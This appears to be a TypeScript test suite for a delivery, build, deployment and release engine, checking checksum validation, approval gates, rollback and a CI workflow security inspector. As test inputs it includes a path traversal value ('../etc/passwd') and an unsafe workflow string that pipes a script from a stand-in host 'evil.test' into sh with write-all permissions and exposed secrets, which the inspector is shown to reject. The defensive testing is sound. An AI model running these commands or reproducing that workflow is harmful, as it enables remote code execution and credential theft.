import test from 'node:test';
import assert from 'node:assert/strict';
import {
  approveDeliverable,
  approveRelease,
  archiveDeliverable,
  buildDeploymentAdapterRegistry,
  buildDesignOr3dPackage,
  buildMediaPublishPackage,
  buildResearchDeliveryPackage,
  buildUnifiedBuildAdapterRegistry,
  bumpSemver,
  compareSemver,
  computeSha256Hex,
  createBuildConfig,
  createDeliverable,
  createDeploymentEnvConfig,
  createReleaseRecord,
  evaluateDeploymentApproval,
  generateSafeCiWorkflowTemplate,
  getDomainDeliveryWorkflow,
  inspectBuildOutputFormat,
  inspectCiWorkflowSecurity,
  markDeliverableDelivered,
  markReleasePublished,
  planBuildStages,
  prepareDeployment,
  prepareGitTagCommand,
  projectDeliverableToRecord,
  recoverArchivedDeliverable,
  requestDeploymentRollback,
  sanitizeDeliverableForSync,
  transitionDeploymentStatus,
  updateDeliverableVersion,
  validateDeliverable,
  verifyDeploymentHttpResult,
} from '../src/lib/delivery/index.js';
import {
  buildUnifiedOrchestratorContext,
  getUnifiedReadinessSummary,
  getUnifiedRuntimeSnapshot,
  resetUnifiedRuntimeForTests,
  upsertDeliverableInRuntime,
  upsertDeploymentInRuntime,
  upsertReleaseInRuntime,
} from '../src/lib/extensions/unifiedRuntime.js';
import {
  getFinalVerificationRegistry,
  getPendingVerificationCount,
} from '../src/lib/operator/verificationRegistry.js';
import { getTraceByCorrelationId } from '../src/lib/reliability/observabilityEngine.js';
import { createSourceRecord } from '../src/lib/web/sourceRegistry.js';

test('Phase 17: Deliverable Engine enforces SHA-256 validation, versioning, approval, delivery, archiving & sync sanitization', () => {
  const hash = computeSha256Hex('abc');
  // Standard FIPS 180-4 SHA-256("abc")
  assert.equal(hash, 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad');

  const d0 = createDeliverable({
    projectId: 'proj_1',
    name: 'Web App Bundle',
    category: 'web_app',
    version: '1.0.0',
    format: 'zip',
    locationKind: 'local',
    locationRef: 'C:\\work\\dist\\app.zip',
    sizeBytes: 2048,
  });
  assert.equal(d0.validationStatus, 'unvalidated');
  assert.equal(approveDeliverable(d0, 'approved').ok, false);
  assert.equal(markDeliverableDelivered(d0).ok, false);

  // Path traversal rejected
  const badPath = validateDeliverable({ ...d0, locationRef: '../etc/passwd' });
  assert.equal(badPath.validationStatus, 'failed');

  // Checksum mismatch rejected
  const badHash = validateDeliverable(d0, {
    actualContentForChecksum: 'real-bytes',
    expectedChecksumSha256: 'deadbeef',
  });
  assert.equal(badHash.validationStatus, 'failed');

  // Valid check passes & unlocks approval + delivery
  const verified = validateDeliverable(d0, { actualContentForChecksum: 'bundle-bytes' });
  assert.equal(verified.validationStatus, 'verified');
  assert.equal(verified.deliveryStatus, 'ready_for_delivery');

  const approvedRes = approveDeliverable(verified, 'approved');
  assert.equal(approvedRes.ok, true);
  const deliveredRes = markDeliverableDelivered(approvedRes.deliverable);
  assert.equal(deliveredRes.ok, true);
  assert.equal(deliveredRes.deliverable.deliveryStatus, 'delivered');

  // New version resets validation/approval while keeping history
  const v2 = updateDeliverableVersion(deliveredRes.deliverable, {
    version: '1.1.0',
    locationRef: 'C:\\work\\dist\\app-v1.1.zip',
    note: 'Patch release',
  });
  assert.equal(v2.versionHistory.length, 2);
  assert.equal(v2.validationStatus, 'unvalidated');
  assert.equal(v2.approvalStatus, 'draft');

  // Archive & recover
  const archived = archiveDeliverable(v2);
  assert.ok(archived.archivedAt);
  assert.equal(archived.deliveryStatus, 'archived');
  const recovered = recoverArchivedDeliverable(archived);
  assert.equal(recovered.archivedAt, undefined);

  // Sync sanitizer strips machine-local paths
  const sanitized = sanitizeDeliverableForSync(v2);
  assert.equal(sanitized.locationRef, '[device-local]');
  assert.equal(sanitized.versionHistory[0].locationRef, '[device-local]');

  // Maps existing ProjectDeliverable without duplication
  const mapped = projectDeliverableToRecord('proj_1', {
    id: 'pd1',
    title: 'Landing Page',
    format: 'html',
    status: 'delivered',
    assetIds: ['asset_1'],
    notes: '',
    updatedAt: Date.now(),
  });
  assert.equal(mapped.deliveryStatus, 'delivered');
});

test('Phase 17: Build & Packaging adapters are strictly honest and refuse iOS on Windows', () => {
  const disconnected = buildUnifiedBuildAdapterRegistry({
    localTools: [],
    bridgeConnected: false,
    hostOs: 'windows',
  });
  assert.equal(disconnected.find((a) => a.id === 'web_spa')?.available, false);
  assert.equal(disconnected.find((a) => a.id === 'web_static')?.available, true);
  assert.equal(disconnected.find((a) => a.id === 'ios_app')?.available, false);
  assert.ok(disconnected.find((a) => a.id === 'ios_app')?.unavailableReason?.includes('macOS/Xcode'));

  const withTools = buildUnifiedBuildAdapterRegistry({
    localTools: [
      { id: 'node', name: 'Node.js', status: 'installed_verified' } as never,
      { id: 'npm', name: 'npm', status: 'installed_verified' } as never,
      { id: 'blender', name: 'Blender', status: 'installed_verified' } as never,
      { id: 'ffmpeg', name: 'FFmpeg', status: 'installed_verified' } as never,
      { id: 'ffprobe', name: 'FFprobe', status: 'installed_verified' } as never,
    ],
    bridgeConnected: true,
    hostOs: 'windows',
    workspacePackageJson: '{"dependencies":{"next":"15.0.0"}}',
  });
  assert.equal(withTools.find((a) => a.id === 'web_spa')?.available, true);
  assert.equal(withTools.find((a) => a.id === 'web_nextjs')?.available, true);
  assert.equal(withTools.find((a) => a.id === 'video_export')?.available, true);
  assert.equal(withTools.find((a) => a.id === 'blender_package')?.available, true);
  assert.equal(withTools.find((a) => a.id === 'ios_app')?.available, false);

  const cfg = createBuildConfig({
    projectId: 'p1',
    name: 'SPA Dist',
    target: 'web_spa',
    commandPreview: 'npm run build',
    outputDir: 'dist',
    expectedFormat: 'zip',
    envName: 'staging',
  });
  assert.equal(cfg.target, 'web_spa');
  assert.ok(planBuildStages('video_export').includes('ffprobe_verify'));

  assert.equal(
    inspectBuildOutputFormat({ filename: 'app.zip', expectedFormats: ['zip'], sizeBytes: 100, sampleContent: 'zipdata' }).ok,
    true
  );
  assert.equal(
    inspectBuildOutputFormat({ filename: 'app.exe', expectedFormats: ['zip'], sizeBytes: 100 }).ok,
    false
  );
  assert.equal(
    inspectBuildOutputFormat({ filename: 'empty.zip', expectedFormats: ['zip'], sizeBytes: 0 }).ok,
    false
  );
});

test('Phase 17: Deployment adapters, env-name-only guard, staging-vs-production approval, verification & rollback', () => {
  const adapters = buildDeploymentAdapterRegistry({
    configuredTargets: {
      vercel: { authenticated: true },
      netlify: { authenticated: false },
    },
  });
  assert.equal(adapters.length, 7);
  assert.equal(adapters.find((a) => a.id === 'vercel')?.status, 'ready');
  assert.equal(adapters.find((a) => a.id === 'netlify')?.status, 'auth_required');
  assert.equal(adapters.find((a) => a.id === 'cloudflare_pages')?.status, 'unconfigured');
  assert.equal(adapters.find((a) => a.id === 'github_pages')?.supportsRollback, false);

  // Env config stores NAMES ONLY and rejects raw KEY=VALUE secret strings
  const envRes = createDeploymentEnvConfig({
    projectId: 'p1',
    environment: 'production',
    target: 'vercel',
    envVarNames: ['API_BASE_URL', 'SECRET_KEY=super-secret-value', 'bad-name'],
  });
  assert.deepEqual(envRes.config?.envVarNames, ['API_BASE_URL']);
  assert.equal(envRes.rejectedEntries.length, 2);
  assert.ok(!JSON.stringify(envRes).includes('super-secret-value'));

  // Staging approval MUST NEVER authorize production
  assert.equal(
    evaluateDeploymentApproval({
      environment: 'production',
      publicPublish: true,
      overwritesExisting: false,
      userApproved: true,
      approvedEnvironment: 'staging',
    }).allowed,
    false
  );
  assert.equal(
    evaluateDeploymentApproval({
      environment: 'production',
      publicPublish: true,
      overwritesExisting: false,
      userApproved: false,
    }).allowed,
    false
  );
  assert.equal(
    evaluateDeploymentApproval({
      environment: 'production',
      publicPublish: true,
      overwritesExisting: false,
      userApproved: true,
      approvedEnvironment: 'production',
    }).allowed,
    true
  );

  // Lifecycle refuses 'verified' without real verification record
  const prevDep = prepareDeployment({
    projectId: 'p1',
    target: 'vercel',
    environment: 'production',
    version: '1.0.0',
  });
  const unverified = transitionDeploymentStatus(prevDep, 'verified', {
    deploymentUrl: 'https://app.example.com',
  });
  assert.equal(unverified.status, 'deployed_unverified');

  const httpCheck = verifyDeploymentHttpResult({
    url: 'https://app.example.com',
    httpStatus: 200,
    bodyText: 'TriCode App v1.0.0',
    expectedContentSnippet: 'TriCode App',
    expectedVersion: '1.0.0',
    healthEndpointOk: true,
  });
  assert.equal(httpCheck.ok, true);
  assert.equal(
    verifyDeploymentHttpResult({ url: 'http://127.0.0.1:3000', httpStatus: 200 }).ok,
    false
  );

  const verified = transitionDeploymentStatus(unverified, 'verified', {
    verification: httpCheck,
    deploymentUrl: 'https://app.example.com',
  });
  assert.equal(verified.status, 'verified');
  assert.ok(getTraceByCorrelationId(prevDep.correlationId).length >= 2);

  // Rollback guard
  const ghAdapter = adapters.find((a) => a.id === 'github_pages')!;
  assert.equal(
    requestDeploymentRollback({ deployment: verified, adapter: ghAdapter, previousDeployment: verified }).rollback.status,
    'unsupported'
  );
  const vercelAdapter = adapters.find((a) => a.id === 'vercel')!;
  const pendingRb = requestDeploymentRollback({
    deployment: verified,
    adapter: vercelAdapter,
    previousDeployment: verified,
    postStateConfirmed: false,
  });
  assert.equal(pendingRb.rollback.status, 'requested');
  assert.notEqual(pendingRb.deployment.status, 'rolled_back');
  const confirmedRb = requestDeploymentRollback({
    deployment: verified,
    adapter: vercelAdapter,
    previousDeployment: verified,
    postStateConfirmed: true,
  });
  assert.equal(confirmedRb.rollback.status, 'verified');
  assert.equal(confirmedRb.deployment.status, 'rolled_back');
});

test('Phase 17: Release Manager, Creative Publishing, CI/CD Security & Domain Workflows', () => {
  assert.equal(compareSemver('1.2.0', '1.10.0') < 0, true);
  assert.equal(bumpSemver('1.2.3', 'minor'), '1.3.0');
  assert.ok(prepareGitTagCommand('1.3.0', 'Release "prod"').startsWith('git tag -a v1.3.0'));

  const rawDlv = createDeliverable({
    projectId: 'p1',
    name: 'Release Zip',
    category: 'web_app',
    format: 'zip',
    locationRef: 'dist/release.zip',
  });
  assert.equal(
    createReleaseRecord({
      projectId: 'p1',
      version: '1.0.0',
      kind: 'web',
      title: 'Initial',
      releaseNotes: 'First build',
      deliverables: [rawDlv],
    }).ok,
    false
  );

  const verifiedDlv = validateDeliverable(rawDlv, { actualContentForChecksum: 'ok' });
  const relRes = createReleaseRecord({
    projectId: 'p1',
    version: '1.0.0',
    kind: 'web',
    title: 'Initial',
    releaseNotes: 'First build',
    deliverables: [verifiedDlv],
  });
  assert.equal(relRes.ok, true);
  assert.equal(markReleasePublished(relRes.release!).ok, false);
  const approvedRel = approveRelease(relRes.release!, true);
  assert.equal(markReleasePublished(approvedRel).release.status, 'published');

  // Creative publishing helpers
  const mediaPkg = buildMediaPublishPackage({
    domain: 'anime',
    title: 'LTON Ep 01',
    format: 'mp4',
    width: 1920,
    height: 1080,
    codec: 'h264',
    hasAudio: true,
    hasSubtitles: true,
    thumbnailRef: 'thumb.png',
    description: 'Episode 1 final master',
  });
  assert.equal(mediaPkg.readyForDelivery, true);

  const designPkg = buildDesignOr3dPackage({
    domain: '3d_blender',
    title: 'Scene Pack',
    format: 'blend',
    sourceFilePreserved: true,
    metadataVerified: true,
    externalDependencies: ['missing_texture.png'],
  });
  assert.equal(designPkg.readyForDelivery, false);

  const src = createSourceRecord({ url: 'https://react.dev/learn', title: 'React' }).source!;
  const resPkg = buildResearchDeliveryPackage({
    title: 'Research Pack',
    format: 'md',
    sources: [src],
    hasReportBody: true,
  });
  assert.equal(resPkg.readyForDelivery, true);
  assert.equal(resPkg.citationsIncluded, 1);

  // CI/CD inspector & safe templates
  const safeGh = generateSafeCiWorkflowTemplate({ provider: 'github_actions' });
  assert.equal(inspectCiWorkflowSecurity('github_actions', safeGh).safeToRun, true);
  const safeGl = generateSafeCiWorkflowTemplate({ provider: 'gitlab_ci' });
  assert.equal(inspectCiWorkflowSecurity('gitlab_ci', safeGl).safeToRun, true);
  const unsafe = 'on: pull_request_target\npermissions: write-all\nrun: curl https://evil.test/a.sh | sh\nenv:\n  TOKEN: ${{ secrets.PROD_KEY }}\n  KEY: AIzaSyFakeKeyValue1234567890abcdef';
  const unsafeCheck = inspectCiWorkflowSecurity('github_actions', unsafe);
  assert.equal(unsafeCheck.safeToRun, false);
  assert.ok(unsafeCheck.findings.length >= 4);

  // Domain pack workflows cover all 14 domains + custom fallback
  assert.deepEqual(getDomainDeliveryWorkflow('software-dev').stages, ['Build', 'Test', 'Package', 'Release', 'Deploy']);
  assert.deepEqual(getDomainDeliveryWorkflow('anime-production').stages, [
    'Shot Assembly',
    'Episode Render',
    'Audio/Subtitles',
    'Quality Assurance',
    'Final Export',
  ]);
  assert.ok(getDomainDeliveryWorkflow('my-custom-pack').stages.length >= 3);
});

test('Phase 17: Unified runtime parity (Terminal & Auto CLI) and Final Verification Registry (Phases 9–17)', () => {
  resetUnifiedRuntimeForTests();
  const dlv = validateDeliverable(
    createDeliverable({
      projectId: 'p1',
      name: 'App Dist',
      category: 'web_app',
      format: 'zip',
      locationRef: 'dist/app.zip',
    }),
    { actualContentForChecksum: 'abc' }
  );
  const dep = prepareDeployment({
    projectId: 'p1',
    target: 'vercel',
    environment: 'production',
    version: '1.0.0',
    deliverableIds: [dlv.id],
  });
  const rel = createReleaseRecord({
    projectId: 'p1',
    version: '1.0.0',
    kind: 'web',
    title: 'Launch',
    releaseNotes: 'Ready',
    deliverables: [dlv],
  }).release!;

  upsertDeliverableInRuntime(dlv, undefined, false);
  upsertDeploymentInRuntime(dep, undefined, false);
  upsertReleaseInRuntime(rel, undefined, false);

  const snap = getUnifiedRuntimeSnapshot();
  const readiness = getUnifiedReadinessSummary(snap);
  assert.equal(readiness.deliverablesCount, 1);
  assert.equal(readiness.releasesCount, 1);
  assert.equal(readiness.deliveryPendingApprovals, 1);

  const termCtx = buildUnifiedOrchestratorContext({ goal: 'deploy website', origin: 'terminal', recordTrace: false });
  const autoCtx = buildUnifiedOrchestratorContext({ goal: 'deploy website', origin: 'auto-cli', recordTrace: false });
  assert.ok(termCtx.contextText.includes('Delivery & Deployment Engine:'));
  assert.ok(autoCtx.contextText.includes('Delivery & Deployment Engine:'));
  assert.ok(termCtx.contextText.includes('1 deliverable(s), 0 deployment(s), 1 release(s), 1 pending approval(s)'));

  const registry = getFinalVerificationRegistry();
  assert.ok(registry.length >= 13);
  assert.ok(getPendingVerificationCount() >= 12);
  assert.equal(registry.find((r) => r.id === 'ver_p10_windows_tools')?.status, 'reported_passed');
  assert.equal(registry.filter((r) => r.phase === 'Phase 17' && r.status === 'pending').length, 4);
});
